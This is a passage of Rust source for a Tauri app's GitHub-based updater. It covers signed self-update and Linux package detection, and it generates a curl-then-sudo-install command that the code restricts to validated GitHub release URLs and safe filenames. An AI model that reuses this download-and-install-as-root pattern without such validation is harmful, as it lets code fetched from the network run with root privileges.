//! GitHub release updates: signed in-app self-update (Windows NSIS, macOS .app, Linux AppImage)
//! and package-manager guidance for externally managed Linux packages (.rpm, .deb, Arch).

use crate::{db::now, state::AppState};
use futures_util::StreamExt;
use serde::{de::DeserializeOwned, Deserialize, Serialize};
use std::{
    path::Path,
    sync::{Arc, Mutex},
    time::{Duration, Instant},
};
use tauri::{AppHandle, Emitter, Manager};
use tauri_plugin_updater::{Update as PendingUpdate, UpdaterExt};

pub const REPO: &str = "Tomato1337/smart-subtitles";
pub const LATEST_JSON_URL: &str =
    "https://github.com/Tomato1337/smart-subtitles/releases/latest/download/latest.json";
pub const RELEASE_TAG_BASE: &str = "https://github.com/Tomato1337/smart-subtitles/releases/tag/";
pub const RELEASE_DOWNLOAD_BASE: &str =
    "https://github.com/Tomato1337/smart-subtitles/releases/download/";
pub const GITHUB_RELEASE_TAG_API: &str =
    "https://api.github.com/repos/Tomato1337/smart-subtitles/releases/tags/";

const CHECK_TIMEOUT: Duration = Duration::from_secs(15);
const NOTES_TIMEOUT: Duration = Duration::from_secs(4);
const PROGRESS_EMIT_INTERVAL: Duration = Duration::from_millis(100);
const MAX_JSON_BYTES: usize = 1024 * 1024;
#[cfg(target_os = "linux")]
const PKG_DETECT_TIMEOUT: Duration = Duration::from_secs(2);

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum UpdateMode {
    SelfUpdate,
    ExternalPackage,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum LinuxPackageKind {
    Rpm,
    Deb,
    Arch,
    Unknown,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UpdateInfo {
    pub current_version: String,
    pub version: String,
    pub pub_date: Option<String>,
    pub notes: String,
    pub release_url: String,
    pub mode: UpdateMode,
    pub package_kind: Option<LinuxPackageKind>,
    pub download_url: Option<String>,
    pub install_command: Option<String>,
    pub skipped: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "status", rename_all = "camelCase")]
pub enum UpdateState {
    Idle {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
    },
    Checking {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
    },
    UpToDate {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
        #[serde(rename = "checkedAt")]
        checked_at: i64,
    },
    Available {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
        update: UpdateInfo,
        #[serde(rename = "checkedAt")]
        checked_at: i64,
    },
    Downloading {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
        update: UpdateInfo,
        downloaded: u64,
        total: Option<u64>,
    },
    Installing {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
        update: UpdateInfo,
    },
    Error {
        #[serde(rename = "currentVersion")]
        current_version: String,
        mode: UpdateMode,
        #[serde(rename = "packageKind")]
        package_kind: Option<LinuxPackageKind>,
        message: String,
        update: Option<UpdateInfo>,
        #[serde(rename = "checkedAt")]
        checked_at: i64,
    },
}

pub struct UpdateRuntime {
    /// Serializes checks and installs so download/state transitions never race.
    op_lock: tokio::sync::Mutex<()>,
    state: Mutex<UpdateState>,
    /// Cached signed Tauri update handle from the last `SelfUpdate` check.
    pending: Mutex<Option<(UpdateInfo, PendingUpdate)>>,
    http: reqwest::Client,
    #[cfg(target_os = "linux")]
    is_appimage: bool,
    #[cfg(target_os = "linux")]
    linux_package_kind: tokio::sync::OnceCell<LinuxPackageKind>,
}

impl UpdateRuntime {
    pub fn new(app: &AppHandle) -> anyhow::Result<Self> {
        let http = build_http_client()?;
        #[cfg(target_os = "linux")]
        let is_appimage = app.env().appimage.is_some();
        #[cfg(not(target_os = "linux"))]
        let _ = app;

        let (mode, package_kind) = initial_platform(
            #[cfg(target_os = "linux")]
            is_appimage,
        );
        let initial = UpdateState::Idle { current_version: current_version(), mode, package_kind };
        Ok(Self {
            op_lock: tokio::sync::Mutex::new(()),
            state: Mutex::new(initial),
            pending: Mutex::new(None),
            http,
            #[cfg(target_os = "linux")]
            is_appimage,
            #[cfg(target_os = "linux")]
            linux_package_kind: tokio::sync::OnceCell::new(),
        })
    }

    pub fn current_state(&self) -> UpdateState {
        self.state.lock().unwrap_or_else(|e| e.into_inner()).clone()
    }

    fn set_and_emit(&self, app: &AppHandle, next: UpdateState) -> UpdateState {
        *self.state.lock().unwrap_or_else(|e| e.into_inner()) = next.clone();
        let _ = app.emit("update:state", &next);
        next
    }

    fn set_pending(&self, item: Option<(UpdateInfo, PendingUpdate)>) {
        *self.pending.lock().unwrap_or_else(|e| e.into_inner()) = item;
    }

    fn take_pending(&self) -> Option<(UpdateInfo, PendingUpdate)> {
        self.pending.lock().unwrap_or_else(|e| e.into_inner()).take()
    }
}

fn current_version() -> String {
    env!("CARGO_PKG_VERSION").to_string()
}

fn user_agent() -> &'static str {
    concat!("smart-subtitle/", env!("CARGO_PKG_VERSION"))
}

fn initial_platform(#[cfg(target_os = "linux")] is_appimage: bool) -> (UpdateMode, Option<LinuxPackageKind>) {
    #[cfg(any(windows, target_os = "macos"))]
    {
        (UpdateMode::SelfUpdate, None)
    }
    #[cfg(target_os = "linux")]
    {
        if is_appimage {
            (UpdateMode::SelfUpdate, None)
        } else {
            (UpdateMode::ExternalPackage, Some(LinuxPackageKind::Unknown))
        }
    }
    #[cfg(not(any(windows, target_os = "macos", target_os = "linux")))]
    {
        (UpdateMode::ExternalPackage, None)
    }
}

/// Resolves `(UpdateMode, Option<LinuxPackageKind>)`, caching Linux package-manager detection once.
async fn platform_info(st: &AppState) -> (UpdateMode, Option<LinuxPackageKind>) {
    #[cfg(any(windows, target_os = "macos"))]
    {
        let _ = st;
        (UpdateMode::SelfUpdate, None)
    }
    #[cfg(target_os = "linux")]
    {
        if st.updater.is_appimage {
            return (UpdateMode::SelfUpdate, None);
        }
        let kind = *st.updater.linux_package_kind.get_or_init(detect_linux_package_kind).await;
        // Fill in the initial Idle state once package-manager detection resolves.
        let updated = {
            let mut s = st.updater.state.lock().unwrap_or_else(|e| e.into_inner());
            if let UpdateState::Idle { package_kind, .. } = &mut *s {
                if *package_kind != Some(kind) {
                    *package_kind = Some(kind);
                    Some(s.clone())
                } else {
                    None
                }
            } else {
                None
            }
        };
        if let Some(next) = updated {
            let _ = st.app.emit("update:state", &next);
        }
        (UpdateMode::ExternalPackage, Some(kind))
    }
    #[cfg(not(any(windows, target_os = "macos", target_os = "linux")))]
    {
        let _ = st;
        (UpdateMode::ExternalPackage, None)
    }
}

/// Pre-resolves platform package detection in the background right after startup.
pub async fn warm_platform(st: &AppState) {
    let _ = platform_info(st).await;
}

/// Current updater state snapshot (awaits one-time Linux package detection if still pending).
pub async fn status(st: &AppState) -> UpdateState {
    let _ = platform_info(st).await;
    st.updater.current_state()
}

/// Synchronizes `UpdateInfo.skipped` in the cached state when `updates.skippedVersion` changes.
pub fn sync_skipped(st: &AppState, skipped_version: &str) {
    let mut changed = false;
    let next = {
        let mut s = st.updater.state.lock().unwrap_or_else(|e| e.into_inner());
        match &mut *s {
            UpdateState::Available { update, .. } => {
                let flag = is_version_skipped(skipped_version, &update.version);
                if update.skipped != flag {
                    update.skipped = flag;
                    changed = true;
                }
            }
            UpdateState::Error { update: Some(update), .. } => {
                let flag = is_version_skipped(skipped_version, &update.version);
                if update.skipped != flag {
                    update.skipped = flag;
                    changed = true;
                }
            }
            _ => {}
        }
        s.clone()
    };
    if let Some((info, _)) = st.updater.pending.lock().unwrap_or_else(|e| e.into_inner()).as_mut() {
        info.skipped = is_version_skipped(skipped_version, &info.version);
    }
    if changed {
        let _ = st.app.emit("update:state", &next);
    }
}

/// Allows redirects only over HTTPS to official GitHub release/API/asset hosts.
pub(crate) fn is_allowed_github_url(u: &url::Url) -> bool {
    if u.scheme() != "https" {
        return false;
    }
    if !u.username().is_empty() || u.password().is_some() {
        return false;
    }
    if u.port_or_known_default() != Some(443) {
        return false;
    }
    let Some(host) = u.host_str() else {
        return false;
    };
    let host = host.trim_end_matches('.').to_ascii_lowercase();
    if host == "github.com" || host == "api.github.com" {
        return true;
    }
    host.strip_suffix(".githubusercontent.com")
        .is_some_and(|sub| !sub.is_empty() && !sub.starts_with('.') && !sub.ends_with('.') && !sub.contains(".."))
}

fn build_http_client() -> anyhow::Result<reqwest::Client> {
    let policy = reqwest::redirect::Policy::custom(|attempt| {
        if attempt.previous().len() >= 5 {
            return attempt.error("слишком много перенаправлений при проверке обновлений");
        }
        if is_allowed_github_url(attempt.url()) {
            attempt.follow()
        } else {
            attempt.error("недопустимое перенаправление при проверке обновлений")
        }
    });
    // System HTTP(S) proxies stay enabled so corporate/proxy setups can still reach GitHub.
    Ok(reqwest::Client::builder()
        .user_agent(user_agent())
        .timeout(CHECK_TIMEOUT)
        .redirect(policy)
        .build()?)
}

pub(crate) fn normalize_version(raw: &str) -> String {
    let s = raw.trim();
    s.strip_prefix('v').or_else(|| s.strip_prefix('V')).unwrap_or(s).to_string()
}

pub(crate) fn parse_semver(raw: &str) -> Result<semver::Version, String> {
    let norm = normalize_version(raw);
    semver::Version::parse(&norm).map_err(|_| format!("некорректная версия: «{raw}»"))
}

pub(crate) fn is_newer_version(current: &str, latest: &str) -> Result<bool, String> {
    let cur = parse_semver(current)?;
    let lat = parse_semver(latest)?;
    Ok(lat > cur)
}

fn is_version_skipped(skipped_cfg: &str, version: &str) -> bool {
    !skipped_cfg.is_empty() && skipped_cfg == version
}

#[derive(Debug, Clone, Deserialize)]
pub(crate) struct LatestManifest {
    pub version: String,
    #[serde(default)]
    pub notes: Option<String>,
    #[serde(default)]
    pub pub_date: Option<String>,
}

pub(crate) fn parse_latest_manifest(bytes: &[u8]) -> Result<LatestManifest, String> {
    let m: LatestManifest =
        serde_json::from_slice(bytes).map_err(|e| format!("некорректный latest.json: {e}"))?;
    let _ = parse_semver(&m.version)?;
    Ok(m)
}

#[derive(Debug, Clone, Deserialize)]
pub(crate) struct GithubRelease {
    #[serde(default)]
    pub body: Option<String>,
    #[serde(default)]
    pub published_at: Option<String>,
    #[serde(default)]
    pub assets: Vec<GithubReleaseAsset>,
}

#[derive(Debug, Clone, Deserialize)]
pub(crate) struct GithubReleaseAsset {
    pub name: String,
    pub browser_download_url: String,
}

async fn read_bytes_bounded(resp: reqwest::Response, max_bytes: usize) -> Result<Vec<u8>, String> {
    if let Some(len) = resp.content_length() {
        if len > max_bytes as u64 {
            return Err("ответ GitHub слишком большой".into());
        }
    }
    let mut out = Vec::new();
    let mut stream = resp.bytes_stream();
    while let Some(chunk) = stream.next().await {
        let chunk = chunk.map_err(format_reqwest_error)?;
        if out.len().saturating_add(chunk.len()) > max_bytes {
            return Err("ответ GitHub слишком большой".into());
        }
        out.extend_from_slice(&chunk);
    }
    Ok(out)
}

async fn read_json_bounded<T: DeserializeOwned>(resp: reqwest::Response, max_bytes: usize) -> Result<T, String> {
    let bytes = read_bytes_bounded(resp, max_bytes).await?;
    serde_json::from_slice(&bytes).map_err(|e| format!("некорректный ответ GitHub: {e}"))
}

async fn fetch_github_release(http: &reqwest::Client, version: &str) -> Option<GithubRelease> {
    let url = format!("{GITHUB_RELEASE_TAG_API}v{version}");
    let resp = match http
        .get(&url)
        .timeout(NOTES_TIMEOUT)
        .header(reqwest::header::ACCEPT, "application/vnd.github+json")
        .send()
        .await
    {
        Ok(r) => r,
        Err(e) => {
            crate::logs::log("app", &format!("updater github release api ({version}): {e}"));
            return None;
        }
    };
    if !resp.status().is_success() {
        crate::logs::log(
            "app",
            &format!("updater github release api ({version}): HTTP {}", resp.status().as_u16()),
        );
        return None;
    }
    match read_json_bounded::<GithubRelease>(resp, MAX_JSON_BYTES).await {
        Ok(rel) => Some(rel),
        Err(e) => {
            crate::logs::log("app", &format!("updater github release parse ({version}): {e}"));
            None
        }
    }
}

#[cfg(any(target_os = "linux", test))]
pub(crate) fn is_dev_build_exe(path: &Path) -> bool {
    let parts: Vec<String> = path
        .components()
        .map(|c| c.as_os_str().to_string_lossy().to_ascii_lowercase())
        .collect();
    for (idx, part) in parts.iter().enumerate() {
        if part == "target" {
            if matches!(parts.get(idx + 1).map(String::as_str), Some("debug" | "release")) {
                return true;
            }
            // Also recognize cross-target cargo directories like `target/x86_64-unknown-linux-gnu/release`.
            if matches!(parts.get(idx + 2).map(String::as_str), Some("debug" | "release")) {
                return true;
            }
        }
    }
    false
}

#[cfg(any(target_os = "linux", test))]
fn distro_token_kind(token: &str) -> Option<LinuxPackageKind> {
    match token {
        "fedora" | "rhel" | "centos" | "rocky" | "almalinux" | "ol" | "suse" | "opensuse" | "sles" | "mageia"
        | "nobara" | "bazzite" => Some(LinuxPackageKind::Rpm),
        t if t.starts_with("opensuse") => Some(LinuxPackageKind::Rpm),
        "debian" | "ubuntu" | "linuxmint" | "pop" | "elementary" | "kali" | "raspbian" | "zorin" | "mx" | "neon" => {
            Some(LinuxPackageKind::Deb)
        }
        "arch" | "archlinux" | "manjaro" | "endeavouros" | "cachyos" | "garuda" | "artix" | "steamos" => {
            Some(LinuxPackageKind::Arch)
        }
        _ => None,
    }
}

/// Parses `/etc/os-release` (`ID` then `ID_LIKE`) into a Linux package family.
#[cfg(any(target_os = "linux", test))]
pub(crate) fn parse_os_release_package_kind(content: &str) -> LinuxPackageKind {
    let mut id: Option<String> = None;
    let mut id_like: Vec<String> = Vec::new();
    for raw in content.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some((key, val)) = line.split_once('=') else {
            continue;
        };
        let key = key.trim();
        let val = val.trim();
        let unquoted = val
            .strip_prefix('"')
            .and_then(|s| s.strip_suffix('"'))
            .or_else(|| val.strip_prefix('\'').and_then(|s| s.strip_suffix('\'')))
            .unwrap_or(val)
            .to_ascii_lowercase();
        match key {
            "ID" => id = Some(unquoted),
            "ID_LIKE" => id_like = unquoted.split_whitespace().map(str::to_string).collect(),
            _ => {}
        }
    }
    if let Some(ref primary) = id {
        if let Some(kind) = distro_token_kind(primary) {
            return kind;
        }
    }
    for tok in &id_like {
        if let Some(kind) = distro_token_kind(tok) {
            return kind;
        }
    }
    LinuxPackageKind::Unknown
}

#[cfg(target_os = "linux")]
async fn exe_owned_by(program: &str, flag: &str, exe: &Path) -> bool {
    if crate::proc::find(program).is_none() {
        return false;
    }
    let mut cmd = crate::proc::command(program);
    cmd.arg(flag).arg(exe);
    let cancel = tokio_util::sync::CancellationToken::new();
    matches!(
        crate::proc::output_cancellable(cmd, PKG_DETECT_TIMEOUT, &cancel).await,
        Ok(out) if out.status.success()
    )
}

#[cfg(target_os = "linux")]
async fn detect_linux_package_kind() -> LinuxPackageKind {
    let exe = std::env::current_exe().ok().map(|p| p.canonicalize().unwrap_or(p));
    if let Some(ref path) = exe {
        if exe_owned_by("rpm", "-qf", path).await {
            return LinuxPackageKind::Rpm;
        }
        if exe_owned_by("dpkg-query", "-S", path).await {
            return LinuxPackageKind::Deb;
        }
        if exe_owned_by("pacman", "-Qo", path).await {
            return LinuxPackageKind::Arch;
        }
        if is_dev_build_exe(path) {
            return LinuxPackageKind::Unknown;
        }
    }
    let os_release = tokio::task::spawn_blocking(|| {
        std::fs::read_to_string("/etc/os-release")
            .or_else(|_| std::fs::read_to_string("/usr/lib/os-release"))
            .ok()
    })
    .await
    .ok()
    .flatten();
    match os_release {
        Some(content) => parse_os_release_package_kind(&content),
        None => LinuxPackageKind::Unknown,
    }
}

pub(crate) fn is_safe_asset_filename(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 200
        && !name.starts_with('.')
        && !name.starts_with('-')
        && !name.contains("..")
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
}

fn package_suffix(kind: LinuxPackageKind) -> Option<&'static str> {
    match kind {
        LinuxPackageKind::Rpm => Some(".rpm"),
        LinuxPackageKind::Deb => Some(".deb"),
        LinuxPackageKind::Arch => Some(".pkg.tar.zst"),
        LinuxPackageKind::Unknown => None,
    }
}

fn asset_matches_kind(name: &str, kind: LinuxPackageKind) -> bool {
    let Some(suffix) = package_suffix(kind) else {
        return false;
    };
    if !name.ends_with(suffix) || name.ends_with(".sig") {
        return false;
    }
    if kind == LinuxPackageKind::Rpm && name.ends_with(".src.rpm") {
        return false;
    }
    true
}

/// Validates that a package download URL stays under our GitHub Releases download prefix, has no
/// shell-breaking characters or query/fragment, and ends with the exact safe filename.
pub(crate) fn validate_download_url(raw_url: &str, filename: &str, kind: LinuxPackageKind) -> Result<(), String> {
    if !is_safe_asset_filename(filename) || !asset_matches_kind(filename, kind) {
        return Err("недопустимое имя файла пакета".into());
    }
    if !raw_url.starts_with(RELEASE_DOWNLOAD_BASE) {
        return Err("ссылка не принадлежит релизу репозитория".into());
    }
    if !raw_url
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b':' | b'/' | b'.' | b'_' | b'-' | b'+'))
    {
        return Err("ссылка содержит недопустимые символы".into());
    }
    let u = url::Url::parse(raw_url).map_err(|_| "некорректный URL пакета".to_string())?;
    if u.scheme() != "https"
        || u.host_str() != Some("github.com")
        || u.port_or_known_default() != Some(443)
        || !u.username().is_empty()
        || u.password().is_some()
        || u.query().is_some()
        || u.fragment().is_some()
    {
        return Err("недопустимый URL пакета".into());
    }
    let rest = &raw_url[RELEASE_DOWNLOAD_BASE.len()..];
    let mut segs = rest.split('/');
    let (Some(tag), Some(url_file), None) = (segs.next(), segs.next(), segs.next()) else {
        return Err("неожиданная структура пути релиза".into());
    };
    if tag.is_empty()
        || tag.contains("..")
        || !tag.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b'+'))
    {
        return Err("некорректный тег релиза в URL".into());
    }
    if url_file != filename {
        return Err("имя файла в URL не совпадает с именем ассета".into());
    }
    Ok(())
}

pub(crate) fn fallback_package_filename(kind: LinuxPackageKind, version: &str) -> Option<String> {
    match kind {
        LinuxPackageKind::Rpm => Some(format!("smart-subtitle-{version}-1.x86_64.rpm")),
        LinuxPackageKind::Deb => Some(format!("smart-subtitle_{version}_amd64.deb")),
        LinuxPackageKind::Arch => Some(format!("smart-subtitle-bin-{version}-1-x86_64.pkg.tar.zst")),
        LinuxPackageKind::Unknown => None,
    }
}

pub(crate) fn build_install_command(kind: LinuxPackageKind, download_url: &str, filename: &str) -> Option<String> {
    if validate_download_url(download_url, filename, kind).is_err() {
        return None;
    }
    match kind {
        LinuxPackageKind::Rpm => Some(format!("curl -fLO '{download_url}' && sudo dnf install './{filename}'")),
        LinuxPackageKind::Deb => Some(format!("curl -fLO '{download_url}' && sudo apt install './{filename}'")),
        LinuxPackageKind::Arch => Some(format!("curl -fLO '{download_url}' && sudo pacman -U './{filename}'")),
        LinuxPackageKind::Unknown => None,
    }
}

fn prefers_host_arch(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    if cfg!(target_arch = "aarch64") {
        lower.contains("aarch64") || lower.contains("arm64")
    } else {
        lower.contains("x86_64") || lower.contains("amd64")
    }
}

pub(crate) fn resolve_package_download(
    kind: LinuxPackageKind,
    version: &str,
    assets: &[GithubReleaseAsset],
) -> (Option<String>, Option<String>) {
    if kind == LinuxPackageKind::Unknown {
        return (None, None);
    }
    let valid_assets: Vec<&GithubReleaseAsset> = assets
        .iter()
        .filter(|a| validate_download_url(&a.browser_download_url, &a.name, kind).is_ok())
        .collect();
    if let Some(asset) = valid_assets
        .iter()
        .copied()
        .find(|a| prefers_host_arch(&a.name))
        .or_else(|| valid_assets.first().copied())
    {
        let cmd = build_install_command(kind, &asset.browser_download_url, &asset.name);
        return (Some(asset.browser_download_url.clone()), cmd);
    }
    let Some(file) = fallback_package_filename(kind, version) else {
        return (None, None);
    };
    let url = format!("{RELEASE_DOWNLOAD_BASE}v{version}/{file}");
    if validate_download_url(&url, &file, kind).is_err() {
        return (None, None);
    }
    let cmd = build_install_command(kind, &url, &file);
    (Some(url), cmd)
}

fn format_reqwest_error(err: reqwest::Error) -> String {
    if err.is_timeout() {
        "Превышено время ожидания ответа от GitHub".into()
    } else if err.is_redirect() {
        "Недопустимое перенаправление при обращении к GitHub".into()
    } else if err.is_connect() {
        "Не удалось подключиться к GitHub".into()
    } else {
        "Ошибка сети при проверке обновлений".into()
    }
}

fn format_updater_error(err: &tauri_plugin_updater::Error) -> String {
    use tauri_plugin_updater::Error;
    match err {
        Error::ReleaseNotFound => "Файл обновлений пока недоступен в последнем релизе на GitHub".into(),
        Error::TargetNotFound(_) | Error::TargetsNotFound(_) => {
            "Для вашей платформы нет файла автообновления в этом релизе".into()
        }
        Error::Minisign(_)
        | Error::Base64(_)
        | Error::SignatureUtf8(_)
        | Error::SignedVersionMismatch { .. }
        | Error::MissingSignedVersion => "Проверка подписи обновления не прошла — установка отменена".into(),
        Error::AuthenticationFailed => "Не удалось получить права для установки обновления".into(),
        Error::Reqwest(e) if e.is_timeout() => "Превышено время ожидания ответа от GitHub".into(),
        Error::Reqwest(_) => "Не удалось подключиться к GitHub".into(),
        Error::Io(e) => format!("Ошибка файловой системы при обновлении: {e}"),
        other => format!("Ошибка обновления: {other}"),
    }
}

fn build_tauri_updater(st: &AppState) -> Result<tauri_plugin_updater::Updater, tauri_plugin_updater::Error> {
    let app_handle = st.app.clone();
    st.app
        .updater_builder()
        .timeout(CHECK_TIMEOUT)
        .header("User-Agent", user_agent())?
        .on_before_exit(move || {
            if let Some(state) = app_handle.try_state::<Arc<AppState>>() {
                state.card_jobs.shutdown();
                // Windows NSIS triggers on_before_exit inside the async download_and_install call,
                // so close sessions on a dedicated OS thread where block_on cannot panic.
                let s = Arc::clone(state.inner());
                let _ = std::thread::spawn(move || {
                    tauri::async_runtime::block_on(async {
                        let _ = tokio::time::timeout(Duration::from_secs(3), s.sessions.close()).await;
                    });
                })
                .join();
            }
            app_handle.cleanup_before_exit();
        })
        .build()
}

fn pick_notes(gh_release: Option<&GithubRelease>, fallback: Option<&str>) -> String {
    if let Some(body) = gh_release.and_then(|r| r.body.as_deref()).map(str::trim).filter(|s| !s.is_empty()) {
        return body.to_string();
    }
    fallback.map(str::trim).unwrap_or_default().to_string()
}

fn pick_pub_date(primary: Option<&str>, gh_release: Option<&GithubRelease>) -> Option<String> {
    primary
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .or_else(|| gh_release.and_then(|r| r.published_at.as_deref()).map(str::trim).filter(|s| !s.is_empty()))
        .map(str::to_string)
}

async fn check_self_update_inner(st: &AppState) -> Result<Option<(UpdateInfo, PendingUpdate)>, String> {
    let updater = build_tauri_updater(st).map_err(|e| {
        crate::logs::log("app", &format!("updater build failed: {e}"));
        format_updater_error(&e)
    })?;
    let maybe_pending = updater.check().await.map_err(|e| {
        crate::logs::log("app", &format!("updater check (self): {e}"));
        format_updater_error(&e)
    })?;
    let Some(pending) = maybe_pending else {
        return Ok(None);
    };
    let version = normalize_version(&pending.version);
    let cur_ver = current_version();
    let gh_release = fetch_github_release(&st.updater.http, &version).await;
    let raw_pub_date = pending.raw_json.get("pub_date").and_then(|v| v.as_str());
    let pub_date = pick_pub_date(raw_pub_date, gh_release.as_ref());
    let notes = pick_notes(gh_release.as_ref(), pending.body.as_deref());
    let skipped = is_version_skipped(&st.cfg().updates.skipped_version, &version);
    let info = UpdateInfo {
        current_version: cur_ver,
        version: version.clone(),
        pub_date,
        notes,
        release_url: format!("{RELEASE_TAG_BASE}v{version}"),
        mode: UpdateMode::SelfUpdate,
        package_kind: None,
        download_url: None,
        install_command: None,
        skipped,
    };
    Ok(Some((info, pending)))
}

async fn check_external_package_inner(
    st: &AppState,
    package_kind: Option<LinuxPackageKind>,
) -> Result<Option<UpdateInfo>, String> {
    let resp = st
        .updater
        .http
        .get(LATEST_JSON_URL)
        .header(reqwest::header::ACCEPT, "application/json")
        .send()
        .await
        .map_err(|e| {
            crate::logs::log("app", &format!("updater fetch latest.json: {e}"));
            format_reqwest_error(e)
        })?;
    if resp.status() == reqwest::StatusCode::NOT_FOUND {
        crate::logs::log("app", "updater latest.json: HTTP 404");
        return Err("Файл обновлений пока недоступен в последнем релизе на GitHub".into());
    }
    if !resp.status().is_success() {
        let code = resp.status().as_u16();
        crate::logs::log("app", &format!("updater latest.json: HTTP {code}"));
        return Err(format!("GitHub вернул ошибку HTTP {code}"));
    }
    let bytes = read_bytes_bounded(resp, MAX_JSON_BYTES).await?;
    let manifest = parse_latest_manifest(&bytes).map_err(|e| {
        crate::logs::log("app", &format!("updater parse latest.json: {e}"));
        "Не удалось разобрать манифест обновления с GitHub".to_string()
    })?;
    let version = normalize_version(&manifest.version);
    let cur_ver = current_version();
    if !is_newer_version(&cur_ver, &version)? {
        return Ok(None);
    }
    let gh_release = fetch_github_release(&st.updater.http, &version).await;
    let pub_date = pick_pub_date(manifest.pub_date.as_deref(), gh_release.as_ref());
    let notes = pick_notes(gh_release.as_ref(), manifest.notes.as_deref());
    let kind = package_kind.unwrap_or(LinuxPackageKind::Unknown);
    let assets = gh_release.as_ref().map(|r| r.assets.as_slice()).unwrap_or(&[]);
    let (download_url, install_command) = resolve_package_download(kind, &version, assets);
    let skipped = is_version_skipped(&st.cfg().updates.skipped_version, &version);
    Ok(Some(UpdateInfo {
        current_version: cur_ver,
        version: version.clone(),
        pub_date,
        notes,
        release_url: format!("{RELEASE_TAG_BASE}v{version}"),
        mode: UpdateMode::ExternalPackage,
        package_kind,
        download_url,
        install_command,
        skipped,
    }))
}

/// Checks GitHub Releases for a newer version. When `manual` is false (startup auto-check),
/// network failures are logged and swallowed without changing state from `Idle`.
pub async fn check(st: &Arc<AppState>, manual: bool) -> Result<UpdateState, String> {
    {
        let cur = st.updater.current_state();
        if matches!(cur, UpdateState::Downloading { .. } | UpdateState::Installing { .. }) {
            return Ok(cur);
        }
        if !manual && !matches!(cur, UpdateState::Idle { .. }) {
            return Ok(cur);
        }
    }
    let _guard = st.updater.op_lock.lock().await;
    {
        let cur = st.updater.current_state();
        if matches!(cur, UpdateState::Downloading { .. } | UpdateState::Installing { .. }) {
            return Ok(cur);
        }
        if !manual && !matches!(cur, UpdateState::Idle { .. }) {
            return Ok(cur);
        }
    }

    let (mode, package_kind) = platform_info(st).await;
    let cur_ver = current_version();
    if manual {
        st.updater.set_and_emit(
            &st.app,
            UpdateState::Checking { current_version: cur_ver.clone(), mode, package_kind },
        );
    }

    let result: Result<Option<UpdateInfo>, String> = match mode {
        UpdateMode::SelfUpdate => match check_self_update_inner(st).await {
            Ok(Some((info, pending))) => {
                st.updater.set_pending(Some((info.clone(), pending)));
                Ok(Some(info))
            }
            Ok(None) => {
                st.updater.set_pending(None);
                Ok(None)
            }
            Err(msg) => Err(msg),
        },
        UpdateMode::ExternalPackage => {
            st.updater.set_pending(None);
            check_external_package_inner(st, package_kind).await
        }
    };

    match result {
        Ok(Some(info)) => {
            crate::logs::log(
                "app",
                &format!("updater ({REPO}): available v{} (current v{})", info.version, cur_ver),
            );
            Ok(st.updater.set_and_emit(
                &st.app,
                UpdateState::Available {
                    current_version: cur_ver,
                    mode,
                    package_kind,
                    update: info,
                    checked_at: now(),
                },
            ))
        }
        Ok(None) => Ok(st.updater.set_and_emit(
            &st.app,
            UpdateState::UpToDate {
                current_version: cur_ver,
                mode,
                package_kind,
                checked_at: now(),
            },
        )),
        Err(message) => {
            if manual {
                Ok(st.updater.set_and_emit(
                    &st.app,
                    UpdateState::Error {
                        current_version: cur_ver,
                        mode,
                        package_kind,
                        message,
                        update: None,
                        checked_at: now(),
                    },
                ))
            } else {
                Ok(st.updater.current_state())
            }
        }
    }
}

/// Downloads, verifies, and installs the pending update (only in `SelfUpdate` mode), then restarts.
pub async fn install(st: &Arc<AppState>) -> Result<(), String> {
    if matches!(
        st.updater.current_state(),
        UpdateState::Downloading { .. } | UpdateState::Installing { .. }
    ) {
        return Err("Обновление уже скачивается или устанавливается".into());
    }
    let _guard = st.updater.op_lock.lock().await;
    if matches!(
        st.updater.current_state(),
        UpdateState::Downloading { .. } | UpdateState::Installing { .. }
    ) {
        return Err("Обновление уже скачивается или устанавливается".into());
    }

    let (mode, package_kind) = platform_info(st).await;
    if mode != UpdateMode::SelfUpdate {
        return Err(
            "Автоматическая установка недоступна для этого типа пакета — скачайте обновление вручную".into(),
        );
    }

    let cur_ver = current_version();
    let (info, pending) = match st.updater.take_pending() {
        Some(pair) => pair,
        None => match check_self_update_inner(st).await {
            Ok(Some(pair)) => pair,
            Ok(None) => {
                st.updater.set_and_emit(
                    &st.app,
                    UpdateState::UpToDate {
                        current_version: cur_ver,
                        mode,
                        package_kind,
                        checked_at: now(),
                    },
                );
                return Err("Установлена последняя версия".into());
            }
            Err(message) => {
                st.updater.set_and_emit(
                    &st.app,
                    UpdateState::Error {
                        current_version: cur_ver,
                        mode,
                        package_kind,
                        message: message.clone(),
                        update: None,
                        checked_at: now(),
                    },
                );
                return Err(message);
            }
        },
    };

    st.updater.set_and_emit(
        &st.app,
        UpdateState::Downloading {
            current_version: cur_ver.clone(),
            mode,
            package_kind,
            update: info.clone(),
            downloaded: 0,
            total: None,
        },
    );

